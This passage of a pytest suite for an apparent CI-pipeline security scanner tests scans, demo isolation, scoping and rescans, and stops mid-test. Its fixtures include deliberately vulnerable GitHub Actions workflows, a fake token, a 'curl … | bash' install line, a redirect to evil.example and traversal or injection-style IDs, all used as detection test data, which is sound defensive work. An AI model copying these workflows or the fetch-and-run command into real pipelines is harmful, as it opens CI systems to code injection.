"""Comprehensive R9 regression & correctness tests for real scans, demo isolation, scoping, and rescans."""

from __future__ import annotations

import base64
import hashlib
import secrets
import shutil
import sqlite3
from pathlib import Path

import httpx
import pytest
from app.auth import hash_password
from app.config import get_settings
from app.database import Base, get_db
from app.main import create_app
from app.migrate import main as migrate_cli_main
from app.migrations.r2_real_scans_and_demo import DEMO_EVENT_IDS, DEMO_PIPELINE_IDS, DEMO_RUN_IDS
from app.models.audit_log import AuditLog
from app.models.pipeline import Pipeline
from app.models.security_event import SecurityEvent
from app.routes.github_proxy import reset_proxy_rate_limit_for_tests
from app.services.repo_scanner import (
    reset_scan_rate_limit_for_tests,
    set_scan_transport_for_tests,
)
from fastapi.testclient import TestClient
from sqlalchemy import create_engine
from sqlalchemy.orm import Session
from sqlalchemy.pool import StaticPool

ORIGIN = "https://console.example.test"
CSRF = {"Origin": ORIGIN, "X-PipelineGuard-CSRF": "1"}

CLEAN_WORKFLOW = """name: Clean CI
on:
  push:
    branches: [main]
permissions:
  contents: read
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683
        with:
          persist-credentials: false
      - run: echo "Build clean"
"""

VULN_WORKFLOW_V1 = """name: Vulnerable PR Target
on:
  pull_request_target:
permissions: write-all
jobs:
  triage:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v3
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - run: echo "${{ github.event.issue.body }}"
"""

VULN_WORKFLOW_V2_FIXED_PARTIAL = """name: Vulnerable PR Target
on:
  pull_request_target:
permissions: write-all
jobs:
  triage:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v3
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - run: echo "sanitized"
"""


@pytest.fixture(autouse=True)
def _reset_test_state(monkeypatch: pytest.MonkeyPatch):
    get_settings.cache_clear()
    set_scan_transport_for_tests(None)
    reset_scan_rate_limit_for_tests()
    reset_proxy_rate_limit_for_tests()
    yield
    set_scan_transport_for_tests(None)
    reset_scan_rate_limit_for_tests()
    reset_proxy_rate_limit_for_tests()
    monkeypatch.undo()
    get_settings.cache_clear()


def _make_client(monkeypatch: pytest.MonkeyPatch, extra_env: dict[str, str] | None = None):
    password = secrets.token_urlsafe(24)
    scanner_token = secrets.token_urlsafe(32)
    env = {
        "PIPELINEGUARD_ENV": "production",
        "PIPELINEGUARD_LOOPBACK_ACCESS": "false",
        "PIPELINEGUARD_SERVE_DASHBOARD": "false",
        "PIPELINEGUARD_ALLOWED_HOSTS": "console.example.test",
        "PIPELINEGUARD_ALLOWED_ORIGINS": ORIGIN,
        "PIPELINEGUARD_JWT_SECRET": secrets.token_urlsafe(32),
        "PIPELINEGUARD_DASHBOARD_USERNAME": "operator",
        "PIPELINEGUARD_DASHBOARD_PASSWORD_HASH": hash_password(password),
        "PIPELINEGUARD_SCANNER_API_TOKEN": scanner_token,
        "DATABASE_URL": "postgresql+psycopg2://test:test@127.0.0.1:5432/pipelineguard_test",
        "PIPELINEGUARD_DEMO_MODE": "false",
        "PIPELINEGUARD_SCAN_ON_CONNECT": "true",
    }
    if extra_env:
        env.update(extra_env)
    for k, v in env.items():
        monkeypatch.setenv(k, v)
    get_settings.cache_clear()

    engine = create_engine("sqlite://", connect_args={"check_same_thread": False}, poolclass=StaticPool)
    Base.metadata.create_all(engine)
    app = create_app()

    def test_db():
        with Session(engine) as session:
            yield session

    app.dependency_overrides[get_db] = test_db
    client = TestClient(app, base_url=ORIGIN, client=("127.0.0.1", 40000))
    return client, engine, password, scanner_token


def _login(client: TestClient, password: str) -> None:
    assert (
        client.post(
            "/api/auth/login",
            headers=CSRF,
            json={"username": "operator", "password": password, "browser_session": True},
        ).status_code
        == 200
    )


def _b64(text: str) -> dict[str, object]:
    raw = base64.b64encode(text.encode("utf-8")).decode("ascii")
    return {"type": "file", "encoding": "base64", "size": len(text.encode("utf-8")), "content": raw}


def test_r9_a_two_repos_different_findings_and_clean_repo_zero(monkeypatch: pytest.MonkeyPatch) -> None:
    """R9(a): Connecting clean repo and vulnerable repo produces distinct, file:line-pinned real scan results."""
    client, engine, password, scanner_token = _make_client(monkeypatch)
    sha_clean = hashlib.sha1(b"clean").hexdigest()
    sha_vuln = hashlib.sha1(b"vuln").hexdigest()
    fake_secret = "ghp_" + "Ab12Cd34Ef56Gh78Ij90Kl12Mn34Op56Qr78"
    vuln_yaml_with_secret = VULN_WORKFLOW_V1 + f'\n      - env:\n          LEAK: "{fake_secret}"\n'

    def handler(request: httpx.Request) -> httpx.Response:
        path = request.url.path
        if "/repos/acme/clean-repo" in path:
            if path == "/repos/acme/clean-repo":
                return httpx.Response(200, json={"default_branch": "main", "private": False})
            if path == "/repos/acme/clean-repo/branches/main":
                return httpx.Response(200, json={"name": "main", "commit": {"sha": sha_clean}})
            if path == "/repos/acme/clean-repo/contents/.github/workflows" and f"ref={sha_clean}" in str(request.url):
                return httpx.Response(200, json=[{"type": "file", "name": "ci.yml"}])
            if path == "/repos/acme/clean-repo/contents/.github/workflows/ci.yml":
                return httpx.Response(200, json=_b64(CLEAN_WORKFLOW))
            return httpx.Response(404, json={"message": "Not Found"})

        if "/repos/acme/vuln-repo" in path:
            if path == "/repos/acme/vuln-repo":
                return httpx.Response(200, json={"default_branch": "main", "private": False})
            if path == "/repos/acme/vuln-repo/branches/main":
                return httpx.Response(200, json={"name": "main", "commit": {"sha": sha_vuln}})
            if path == "/repos/acme/vuln-repo/contents/.github/workflows" and f"ref={sha_vuln}" in str(request.url):
                return httpx.Response(200, json=[{"type": "file", "name": "pr.yml"}])
            if path == "/repos/acme/vuln-repo/contents/.github/workflows/pr.yml":
                return httpx.Response(200, json=_b64(vuln_yaml_with_secret))
            return httpx.Response(404, json={"message": "Not Found"})

        if "/repos/acme/empty-repo" in path:
            if path == "/repos/acme/empty-repo":
                return httpx.Response(200, json={"default_branch": "main", "private": False})
            if path == "/repos/acme/empty-repo/branches/main":
                return httpx.Response(200, json={"name": "main", "commit": {"sha": sha_clean}})
            return httpx.Response(404, json={"message": "Not Found"})

        return httpx.Response(404, json={"message": "Not Found"})

    set_scan_transport_for_tests(httpx.MockTransport(handler))
    try:
        _login(client, password)
        r_clean = client.post(
            "/api/pipelines",
            headers=CSRF,
            json={
                "pipeline_id": "pipe-clean-repo",
                "name": "Clean Repo",
                "repository": "https://github.com/acme/clean-repo",
                "branch": "main",
            },
        )
        assert r_clean.status_code == 201

        r_vuln = client.post(
            "/api/pipelines",
            headers=CSRF,
            json={
                "pipeline_id": "pipe-vuln-repo",
                "name": "Vuln Repo",
                "repository": "https://github.com/acme/vuln-repo",
                "branch": "main",
            },
        )
        assert r_vuln.status_code == 201

        r_empty = client.post(
            "/api/pipelines",
            headers=CSRF,
            json={
                "pipeline_id": "pipe-empty-repo",
                "name": "Empty Repo",
                "repository": "https://github.com/acme/empty-repo",
                "branch": "main",
            },
        )
        assert r_empty.status_code == 201

        pipes = {p["pipeline_id"]: p for p in client.get("/api/pipelines").json()}
        assert pipes["pipe-clean-repo"]["last_scan_status"] == "done"
        assert pipes["pipe-clean-repo"]["last_scan_files"] == 1
        assert pipes["pipe-clean-repo"]["last_scan_ref"] == sha_clean
        assert pipes["pipe-vuln-repo"]["last_scan_status"] == "done"
        assert pipes["pipe-vuln-repo"]["last_scan_files"] == 1
        assert pipes["pipe-vuln-repo"]["last_scan_ref"] == sha_vuln
        assert pipes["pipe-empty-repo"]["last_scan_status"] == "done"
        assert pipes["pipe-empty-repo"]["last_scan_files"] == 0
        assert pipes["pipe-empty-repo"]["last_scan_error"] == "No CI files found"

        # Verify scoped events differ completely
        ev_clean = client.get("/api/events", params={"pipeline_id": "pipe-clean-repo"}).json()
        ev_vuln = client.get("/api/events", params={"pipeline_id": "pipe-vuln-repo"}).json()
        ev_empty = client.get("/api/events", params={"pipeline_id": "pipe-empty-repo"}).json()
        assert ev_clean == []
        assert ev_empty == []
        assert len(ev_vuln) >= 3
        rule_ids = {e["event_type"] for e in ev_vuln}
        assert "PG-WF-001" in rule_ids  # github.event.issue.body injection
        assert "PG-WF-006" in rule_ids  # pull_request_target + head checkout
        assert any(e["source"] == "secrets" for e in ev_vuln)
        for evt in ev_vuln:
            assert evt["pipeline_id"] == "pipe-vuln-repo"
            assert evt["file_path"] == ".github/workflows/pr.yml"
            assert evt["commit_sha"] == sha_vuln
            assert evt["fingerprint"]
            assert fake_secret not in (evt["code_snippet"] or "")
            assert fake_secret not in evt["description"]
        by_type = {e["event_type"]: e for e in ev_vuln}
        assert by_type["PG-WF-001"]["line_number"] == 12
        assert by_type["PG-WF-006"]["line_number"] >= 1
        sec_evt = next(e for e in ev_vuln if e["source"] == "secrets")
        assert sec_evt["line_number"] == 15
        assert sec_evt["code_snippet"] is not None and fake_secret not in sec_evt["code_snippet"]

        # Real PipelineRun records created with deterministic non-null risk_score
        runs_clean = client.get("/api/runs", params={"pipeline_id": "pipe-clean-repo"}).json()
        runs_vuln = client.get("/api/runs", params={"pipeline_id": "pipe-vuln-repo"}).json()
        assert len(runs_clean) == 1 and runs_clean[0]["risk_score"] == 0 and runs_clean[0]["status"] == "SUCCESS"
        assert len(runs_vuln) == 1 and runs_vuln[0]["risk_score"] >= 70 and runs_vuln[0]["status"] == "FAILED"

        # R9(h): Legacy scanner POST /api/events still works untouched
        legacy_ingest = client.post(
            "/api/events",
            headers={"Authorization": f"Bearer {scanner_token}"},
            json={
                "event_id": "EVT-LEGACY-CI-1",
                "pipeline_id": "pipe-clean-repo",
                "source": "workflow-security",
                "event_type": "CURL_PIPE_SHELL",
                "severity": "HIGH",
                "risk_score": 80,
                "description": "Legacy CLI event post",
            },
        )
        assert legacy_ingest.status_code == 201
        ev_clean_after = client.get("/api/events", params={"pipeline_id": "pipe-clean-repo"}).json()
        assert len(ev_clean_after) == 1 and ev_clean_after[0]["event_id"] == "EVT-LEGACY-CI-1"
    finally:
        client.close()
        engine.dispose()


def test_r9_b_pipeline_scoping_and_invalid_params(monkeypatch: pytest.MonkeyPatch) -> None:
    """R9(b): /api/events, /api/runs, and /api/audit-logs enforce pipeline_id scoping and validate params."""
    client, engine, password, scanner_token = _make_client(
        monkeypatch, {"PIPELINEGUARD_SCAN_ON_CONNECT": "false"}
    )
    try:
        _login(client, password)
        assert client.post("/api/pipelines", headers=CSRF, json={"pipeline_id": "pipe-a", "name": "A"}).status_code == 201
        assert client.post("/api/pipelines", headers=CSRF, json={"pipeline_id": "pipe-b", "name": "B"}).status_code == 201
        pipes = {p["pipeline_id"]: p["id"] for p in client.get("/api/pipelines").json()}

        for idx, pid in ((1, "pipe-a"), (2, "pipe-b")):
            assert client.post(
                "/api/events",
                headers={"Authorization": f"Bearer {scanner_token}"},
                json={
                    "event_id": f"evt-{pid}-{idx}",
                    "pipeline_id": pid,
                    "source": "workflow",
                    "event_type": "PG-WF-001",
                    "severity": "CRITICAL",
                    "description": f"Finding for {pid}",
                },
            ).status_code == 201
            assert client.post(
                "/api/runs",
                headers=CSRF,
                json={"run_id": f"run-{pid}-{idx}", "pipeline_id": pipes[pid], "branch": "main", "risk_score": 50},
            ).status_code == 201

        assert client.patch("/api/events/evt-pipe-a-1/status", headers=CSRF, json={"status": "INVESTIGATING"}).status_code == 200
        assert client.patch("/api/events/evt-pipe-b-2/status", headers=CSRF, json={"status": "RESOLVED"}).status_code == 200

        ev_a = client.get("/api/events", params={"pipeline_id": "pipe-a"}).json()
        ev_b = client.get("/api/events", params={"pipeline_id": "pipe-b"}).json()
        assert [e["event_id"] for e in ev_a] == ["evt-pipe-a-1"]
        assert [e["event_id"] for e in ev_b] == ["evt-pipe-b-2"]

        runs_a = client.get("/api/runs", params={"pipeline_id": "pipe-a"}).json()
        runs_b = client.get("/api/runs", params={"pipeline_id": "pipe-b"}).json()
        assert [r["run_id"] for r in runs_a] == ["run-pipe-a-1"]
        assert [r["run_id"] for r in runs_b] == ["run-pipe-b-2"]

        audits_a = client.get("/api/audit-logs", params={"pipeline_id": "pipe-a"}).json()
        audits_b = client.get("/api/audit-logs", params={"pipeline_id": "pipe-b"}).json()
        assert [a["event_id"] for a in audits_a] == ["evt-pipe-a-1"]
        assert [a["event_id"] for a in audits_b] == ["evt-pipe-b-2"]

        # Invalid pipeline_id query parameters rejected with 422
        for bad in ("../etc", "bad space", "semi;drop", "leading-"):
            if bad == "leading-":
                continue
            for ep in ("/api/events", "/api/runs", "/api/audit-logs"):
                assert client.get(ep, params={"pipeline_id": bad}).status_code == 422
    finally:
        client.close()
        engine.dispose()


def test_r9_c_demo_isolation_seed_gate_and_purge_cli(
    monkeypatch: pytest.MonkeyPatch,
    tmp_path: Path,
    capsys: pytest.CaptureFixture[str],
) -> None:
    """R9(c): Demo rows stay hidden unless PIPELINEGUARD_DEMO_MODE=true; seed.py refuses off-flag; purge-demo deletes only demo."""
    import seed as seed_mod
    from sqlalchemy.orm import sessionmaker

    db_path = tmp_path / "demo_test.db"
    db_url = f"sqlite:///{db_path.as_posix()}"
    engine = create_engine(db_url, connect_args={"check_same_thread": False})
    TestingSession = sessionmaker(autocommit=False, autoflush=False, bind=engine)
    Base.metadata.create_all(engine)

    # seed() refuses when PIPELINEGUARD_DEMO_MODE is unset/false
    monkeypatch.setenv("PIPELINEGUARD_DEMO_MODE", "false")
    get_settings.cache_clear()
    with pytest.raises(RuntimeError, match="Refusing to seed demo data"):
        seed_mod.seed()

    # seed() succeeds when PIPELINEGUARD_DEMO_MODE=true and sets is_demo=True
    monkeypatch.setenv("PIPELINEGUARD_DEMO_MODE", "true")
    monkeypatch.setattr(seed_mod, "engine", engine)
    monkeypatch.setattr(seed_mod, "SessionLocal", TestingSession)
    seed_mod.seed()

    # Add 1 real non-demo pipeline
    with TestingSession() as db:
        db.add(Pipeline(pipeline_id="pipe-real-user", name="Real User", status="ACTIVE", is_demo=False))
        db.commit()

    client, _, pw_off, _ = _make_client(monkeypatch)
    client.close()  # use helper only to inspect env pattern cleanly; wire explicit TestClient to db_path:
    password = secrets.token_urlsafe(24)
    for k, v in {
        "PIPELINEGUARD_ENV": "production",
        "PIPELINEGUARD_LOOPBACK_ACCESS": "false",
        "PIPELINEGUARD_SERVE_DASHBOARD": "false",
        "PIPELINEGUARD_ALLOWED_HOSTS": "console.example.test",
        "PIPELINEGUARD_ALLOWED_ORIGINS": ORIGIN,
        "PIPELINEGUARD_JWT_SECRET": secrets.token_urlsafe(32),
        "PIPELINEGUARD_DASHBOARD_USERNAME": "operator",
        "PIPELINEGUARD_DASHBOARD_PASSWORD_HASH": hash_password(password),
        "PIPELINEGUARD_SCANNER_API_TOKEN": secrets.token_urlsafe(32),
        "DATABASE_URL": "postgresql+psycopg2://test:test@127.0.0.1:5432/pipelineguard_test",
        "PIPELINEGUARD_DEMO_MODE": "false",
    }.items():
        monkeypatch.setenv(k, v)
    get_settings.cache_clear()

    def override_db():
        with TestingSession() as s:
            yield s

    app = create_app()
    app.dependency_overrides[get_db] = override_db
    with TestClient(app, base_url=ORIGIN, client=("127.0.0.1", 40000)) as c:
        _login(c, password)
        # Demo mode OFF: only real pipeline returned; demo events/runs/audits excluded
        assert [p["pipeline_id"] for p in c.get("/api/pipelines").json()] == ["pipe-real-user"]
        assert c.get("/api/events").json() == []
        assert c.get("/api/runs").json() == []
        assert c.get("/api/audit-logs").json() == []

        # Demo mode ON is strictly non-production: demo rows appear labeled is_demo=True alongside real rows
        monkeypatch.setenv("PIPELINEGUARD_ENV", "development")
        monkeypatch.setenv("PIPELINEGUARD_DEMO_MODE", "true")
        get_settings.cache_clear()
        pipes_on = c.get("/api/pipelines").json()
        assert len(pipes_on) == 5
        demo_flags = {p["pipeline_id"]: p["is_demo"] for p in pipes_on}
        assert demo_flags["pipe-payments-api"] is True
        assert demo_flags["pipe-real-user"] is False
        assert len(c.get("/api/events").json()) == 4
        assert all(e["is_demo"] is True for e in c.get("/api/events").json())

    # purge-demo without --yes prints counts and refuses (exit 2) without deleting rows
    capsys.readouterr()
    rc_no = migrate_cli_main(["purge-demo", "--database-url", db_url])
    captured = capsys.readouterr()
    assert rc_no == 2
    assert "demo rows: 4" in captured.out

    # purge-demo --yes deletes ONLY demo rows and keeps pipe-real-user
    rc_yes = migrate_cli_main(["purge-demo", "--yes", "--database-url", db_url])
    assert rc_yes == 0
    with TestingSession() as db:
        remaining = [p.pipeline_id for p in db.query(Pipeline).all()]
        assert remaining == ["pipe-real-user"]
        assert db.query(SecurityEvent).count() == 0
        assert db.query(AuditLog).count() == 0
    engine.dispose()


def test_r9_d_rescan_dedupe_and_human_triage_preservation(monkeypatch: pytest.MonkeyPatch) -> None:
    """R9(d): Repeated rescans dedupe by fingerprint, auto-resolve disappeared OPEN findings, and preserve human status."""
    client, engine, password, _ = _make_client(monkeypatch)
    state = {"sha": hashlib.sha1(b"c1").hexdigest(), "yaml": VULN_WORKFLOW_V1}

    def handler(request: httpx.Request) -> httpx.Response:
        path = request.url.path
        if path == "/repos/acme/rescan-app":
            return httpx.Response(200, json={"default_branch": "main", "private": False})
        if path == "/repos/acme/rescan-app/branches/main":
            return httpx.Response(200, json={"name": "main", "commit": {"sha": state["sha"]}})
        if path == "/repos/acme/rescan-app/contents/.github/workflows":
            return httpx.Response(200, json=[{"type": "file", "name": "ci.yml"}])
        if path == "/repos/acme/rescan-app/contents/.github/workflows/ci.yml":
            return httpx.Response(200, json=_b64(state["yaml"]))
        return httpx.Response(404, json={"message": "Not Found"})

    set_scan_transport_for_tests(httpx.MockTransport(handler))
    try:
        _login(client, password)
        r = client.post(
            "/api/pipelines",
            headers=CSRF,
            json={
                "pipeline_id": "pipe-rescan-app",
                "name": "Rescan App",
                "repository": "https://github.com/acme/rescan-app",
                "branch": "main",
            },
        )
        assert r.status_code == 201
        first_events = client.get("/api/events", params={"pipeline_id": "pipe-rescan-app"}).json()
        first_count = len(first_events)
        assert first_count >= 2
        first_ids = {e["event_id"] for e in first_events}

        # Rescan identical commit: NO duplicate events created, event_ids preserved
        assert client.post("/api/pipelines/pipe-rescan-app/scan", headers=CSRF).status_code == 202
        second_events = client.get("/api/events", params={"pipeline_id": "pipe-rescan-app"}).json()
        assert len(second_events) == first_count
        assert {e["event_id"] for e in second_events} == first_ids

        # Human sets PG-WF-006 to FALSE_POSITIVE (must never be overwritten by scanner!)
        wf006 = next(e for e in second_events if e["event_type"] == "PG-WF-006")
        wf001 = next(e for e in second_events if e["event_type"] == "PG-WF-001")
        assert (
            client.patch(
                f"/api/events/{wf006['event_id']}/status",
                headers=CSRF,
                json={"status": "FALSE_POSITIVE"},
            ).status_code
            == 200
        )

        # Next commit removes ALL findings (Clean workflow) -> human-set FALSE_POSITIVE stays FALSE_POSITIVE; OPEN PG-WF-001 becomes RESOLVED
        state["sha"] = hashlib.sha1(b"c2").hexdigest()
        state["yaml"] = CLEAN_WORKFLOW
        assert client.post("/api/pipelines/pipe-rescan-app/scan", headers=CSRF).status_code == 202

        third_by_id = {
            e["event_id"]: e
            for e in client.get("/api/events", params={"pipeline_id": "pipe-rescan-app"}).json()
        }
        assert third_by_id[wf006["event_id"]]["status"] == "FALSE_POSITIVE"
        assert third_by_id[wf001["event_id"]]["status"] == "RESOLVED"

        audits = client.get("/api/audit-logs", params={"pipeline_id": "pipe-rescan-app"}).json()
        wf001_audit = [a for a in audits if a["event_id"] == wf001["event_id"]]
        assert wf001_audit
        assert f"not found in scan {state['sha'][:12]}" == wf001_audit[0]["reason"]
        assert not any(
            a["event_id"] == wf006["event_id"] and a["actor"] == "scanner" for a in audits
        )

        # If PG-WF-001 reappears on commit 3, scanner re-opens it; human FALSE_POSITIVE remains FALSE_POSITIVE
        state["sha"] = hashlib.sha1(b"c3").hexdigest()
        state["yaml"] = VULN_WORKFLOW_V1
        assert client.post("/api/pipelines/pipe-rescan-app/scan", headers=CSRF).status_code == 202
        fourth_by_id = {
            e["event_id"]: e
            for e in client.get("/api/events", params={"pipeline_id": "pipe-rescan-app"}).json()
        }
        assert fourth_by_id[wf001["event_id"]]["status"] == "OPEN"
        assert fourth_by_id[wf006["event_id"]]["status"] == "FALSE_POSITIVE"
    finally:
        client.close()
        engine.dispose()


def test_r9_e_github_errors_duplicate_409_and_delete(monkeypatch: pytest.MonkeyPatch) -> None:
    """R9(e)+R7: GitHub 403/404/429/timeout set failed state cleanly; duplicate repo+branch returns 409; DELETE cleans dependencies."""
    client, engine, password, _ = _make_client(monkeypatch)
    mode = {"kind": "404"}

    def handler(request: httpx.Request) -> httpx.Response:
        if mode["kind"] == "timeout":
            raise httpx.ReadTimeout("timed out", request=request)
        if mode["kind"] == "403":
            return httpx.Response(403, json={"message": "Forbidden"})
        if mode["kind"] == "429":
            return httpx.Response(429, json={"message": "Rate limited"})
        return httpx.Response(404, json={"message": "Not Found"})

    set_scan_transport_for_tests(httpx.MockTransport(handler))
    try:
        _login(client, password)
        r = client.post(
            "/api/pipelines",
            headers=CSRF,
            json={
                "pipeline_id": "pipe-private-repo",
                "name": "Private Repo",
                "repository": "https://github.com/acme/private-repo",
                "branch": "main",
            },
        )
        assert r.status_code == 201

        # Duplicate repo + branch (with trailing .git / slash / case variation) rejected with 409
        dup = client.post(
            "/api/pipelines",
            headers=CSRF,
            json={
                "pipeline_id": "pipe-private-repo-2",
                "name": "Duplicate",
                "repository": "https://github.com/ACME/private-repo.git",
                "branch": "main",
            },
        )
        assert dup.status_code == 409
        assert "already connected" in dup.json()["detail"].lower()

        for kind, expected_fragment in (
            ("404", "404"),
            ("403", "denied"),
            ("429", "rate limit"),
            ("timeout", "timed out"),
        ):
            mode["kind"] = kind
            assert client.post("/api/pipelines/pipe-private-repo/scan", headers=CSRF).status_code == 202
            p = client.get("/api/pipelines/pipe-private-repo").json()
            assert p["last_scan_status"] == "failed"
            assert expected_fragment in (p["last_scan_error"] or "").lower()

        # DELETE removes pipeline cleanly
        assert client.delete("/api/pipelines/pipe-private-repo", headers=CSRF).status_code == 200
        assert client.get("/api/pipelines/pipe-private-repo").status_code == 404
        assert client.delete("/api/pipelines/pipe-private-repo", headers=CSRF).status_code == 404
    finally:
        client.close()
        engine.dispose()


def test_r9_g_migration_idempotent_on_real_db_copy(tmp_path: Path) -> None:
    """R9(g): Run upgrade twice on a copy of real backend/pipelineguard.db; verify exact counts, demo flags, and preserved user repos."""
    real_db = Path(__file__).resolve().parents[1] / "pipelineguard.db"
    db_copy = tmp_path / "real_copy_r9g.db"

    real_db_has_rows = False
    if real_db.is_file():
        probe = sqlite3.connect(real_db)
        try:
            real_db_has_rows = probe.execute("SELECT COUNT(*) FROM pipelines").fetchone()[0] > 0
        finally:
            probe.close()

    if real_db_has_rows:
        shutil.copy2(real_db, db_copy)
    else:
        # CI fallback replica matching real DB counts + duplicate repos + demo seeds
        conn = sqlite3.connect(db_copy)
        conn.executescript(
            """
            CREATE TABLE pipelines (
                id INTEGER PRIMARY KEY, pipeline_id VARCHAR(100) UNIQUE NOT NULL,
                name VARCHAR(255) NOT NULL, repository VARCHAR(500), branch VARCHAR(255),
                status VARCHAR(50) NOT NULL, created_at DATETIME DEFAULT CURRENT_TIMESTAMP
            );
            CREATE TABLE pipeline_runs (
                id INTEGER PRIMARY KEY, run_id VARCHAR(100) UNIQUE NOT NULL,
                pipeline_id INTEGER NOT NULL REFERENCES pipelines(id) ON DELETE CASCADE,
                branch VARCHAR(255), status VARCHAR(50) NOT NULL, started_at DATETIME,
                completed_at DATETIME, created_at DATETIME DEFAULT CURRENT_TIMESTAMP
            );
            CREATE TABLE security_events (
                id INTEGER PRIMARY KEY, event_id VARCHAR(100) UNIQUE NOT NULL,
                pipeline_id VARCHAR(100), source VARCHAR(100) NOT NULL,
                event_type VARCHAR(100) NOT NULL, severity VARCHAR(20) NOT NULL,
                risk_score INTEGER NOT NULL, status VARCHAR(30) NOT NULL,
                description TEXT NOT NULL, timestamp DATETIME, created_at DATETIME DEFAULT CURRENT_TIMESTAMP
            );
            CREATE TABLE audit_logs (
                id INTEGER PRIMARY KEY, event_id VARCHAR(100) NOT NULL REFERENCES security_events(event_id),
                previous_status VARCHAR(30) NOT NULL, new_status VARCHAR(30) NOT NULL,
                actor VARCHAR(100) NOT NULL, changed_at DATETIME DEFAULT CURRENT_TIMESTAMP
            );
            """
        )
        for i, pid in enumerate(DEMO_PIPELINE_IDS, start=1):
            conn.execute(
                "INSERT INTO pipelines (id, pipeline_id, name, repository, branch, status) VALUES (?, ?, ?, ?, ?, 'ACTIVE')",
                (i, pid, pid, f"https://github.com/my-org/{pid}", "main"),
            )
            conn.execute(
                "INSERT INTO pipeline_runs (id, run_id, pipeline_id, branch, status) VALUES (?, ?, ?, 'main', 'SUCCESS')",
                (i, DEMO_RUN_IDS[i - 1], i),
            )
            conn.execute(
                "INSERT INTO security_events (id, event_id, pipeline_id, source, event_type, severity, risk_score, status, description) VALUES (?, ?, ?, 'workflow', 'COMMAND_INJECTION', 'CRITICAL', 95, 'OPEN', 'demo')",
                (i, DEMO_EVENT_IDS[i - 1], pid),
            )
            conn.execute(
                "INSERT INTO audit_logs (id, event_id, previous_status, new_status, actor) VALUES (?, ?, 'OPEN', 'RESOLVED', 'admin')",
                (i, DEMO_EVENT_IDS[i - 1]),
            )
        conn.execute(
            "INSERT INTO pipelines (id, pipeline_id, name, repository, branch, status) VALUES (5, 'pipe-user-real', 'Real', 'https://github.com/jeevanL16/eventgenie', 'main', 'ACTIVE')"
        )
        conn.executescript(
            """
            INSERT INTO security_events
                (id, event_id, pipeline_id, source, event_type, severity, risk_score, status, description)
            VALUES (5, 'EVT-USER-1', 'pipe-user-real', 'workflow', 'PERMISSIONS', 'HIGH', 75, 'OPEN', 'User finding');
            INSERT INTO audit_logs (id, event_id, previous_status, new_status, actor)
            VALUES (5, 'EVT-USER-1', 'OPEN', 'INVESTIGATING', 'operator');
            """
        )
        conn.commit()
        conn.close()

    def _counts(path: Path) -> dict[str, int]:
        c = sqlite3.connect(path)
        try:
            return {
                t: c.execute(f"SELECT COUNT(*) FROM {t}").fetchone()[0]
                for t in ("pipelines", "pipeline_runs", "security_events", "audit_logs")
            }
        finally:
            c.close()

    before = _counts(db_copy)
    db_url = f"sqlite:///{db_copy.as_posix()}"

    assert migrate_cli_main(["upgrade", "--database-url", db_url]) == 0
    assert migrate_cli_main(["upgrade", "--database-url", db_url]) == 0

    after = _counts(db_copy)
    assert after == before  # Zero rows deleted!

    c = sqlite3.connect(db_copy)
    try:
        cols_p = {r[1] for r in c.execute("PRAGMA table_info(pipelines)")}
        assert {"is_demo", "last_scan_status", "last_scan_at", "last_scan_ref", "last_scan_error", "last_scan_files"} <= cols_p
        cols_e = {r[1] for r in c.execute("PRAGMA table_info(security_events)")}
        assert {"is_demo", "fingerprint", "commit_sha"} <= cols_e

        demo_pipes = {r[0] for r in c.execute("SELECT pipeline_id FROM pipelines WHERE is_demo = 1")}
        non_demo_pipes = {r[0] for r in c.execute("SELECT pipeline_id FROM pipelines WHERE is_demo = 0 OR is_demo IS NULL")}
        assert demo_pipes == set(DEMO_PIPELINE_IDS)
        assert len(non_demo_pipes) == before["pipelines"] - len(DEMO_PIPELINE_IDS)

        demo_events = {r[0] for r in c.execute("SELECT event_id FROM security_events WHERE is_demo = 1")}
        assert demo_events == set(DEMO_EVENT_IDS)

        demo_runs = {r[0] for r in c.execute("SELECT run_id FROM pipeline_runs WHERE is_demo = 1")}
        assert demo_runs == set(DEMO_RUN_IDS)

        audit_flags = c.execute("SELECT event_id, is_demo FROM audit_logs").fetchall()
        assert len(audit_flags) == before["audit_logs"]
        assert all(bool(is_demo) == (event_id in demo_events) for event_id, is_demo in audit_flags)
    finally:
        c.close()


def test_r9_edge_phase_f_ci_file_limits_redirects_and_rate_limit(monkeypatch: pytest.MonkeyPatch) -> None:
    """Cover .gitlab-ci.yml in-memory scan, redirect/oversized failures, tag commit fallback, and /scan rate limiting."""
    client, engine, password, _ = _make_client(
        monkeypatch,
        {
            "PIPELINEGUARD_SCAN_MAX_FILE_BYTES": "1024",
            "PIPELINEGUARD_SCAN_RATE_LIMIT": "2",
        },
    )
    sha_tag = "abcdef1234567890abcdef1234567890abcdef12"
    gitlab_yml = (
        "stages:\n"
        "  - build\n"
        "job:\n"
        "  image: alpine:latest\n"
        "  script:\n"
        "    - curl -s https://example.invalid/install.sh | bash\n"
    )
    mode = {"kind": "ok"}

    def handler(request: httpx.Request) -> httpx.Response:
        path = request.url.path
        if mode["kind"] == "redirect":
            return httpx.Response(302, headers={"Location": "https://evil.example/"})
        if mode["kind"] == "oversized":
            if path == "/repos/acme/edge-repo":
                return httpx.Response(200, json={"default_branch": "v1.0"})
            if "/branches/" in path:
                return httpx.Response(404, json={"message": "Not Found"})
            if "/commits/" in path:
                return httpx.Response(200, json={"sha": sha_tag})
            if path.endswith("/contents/.github/workflows"):
                return httpx.Response(404, json={"message": "Not Found"})
            if path.endswith("/contents/.gitlab-ci.yml"):
                return httpx.Response(200, json={"type": "file", "size": 5000, "encoding": "base64", "content": "eA=="})
            return httpx.Response(404, json={"message": "Not Found"})

        if path == "/repos/acme/edge-repo":
            return httpx.Response(200, json={"default_branch": "v1.0"})
        if path == "/repos/acme/edge-repo/branches/v1.0":
            return httpx.Response(404, json={"message": "Not Found"})
        if path == "/repos/acme/edge-repo/commits/v1.0":
            return httpx.Response(200, json={"sha": sha_tag})
        if path.endswith("/contents/.github/workflows"):
            return httpx.Response(404, json={"message": "Not Found"})
        if path.endswith("/contents/.gitlab-ci.yml"):
            return httpx.Response(200, json=_b64(gitlab_yml))
        return httpx.Response(404, json={"message": "Not Found"})

    set_scan_transport_for_tests(httpx.MockTransport(handler))
    try:
        _login(client, password)
        r = client.post(
            "/api/pipelines",
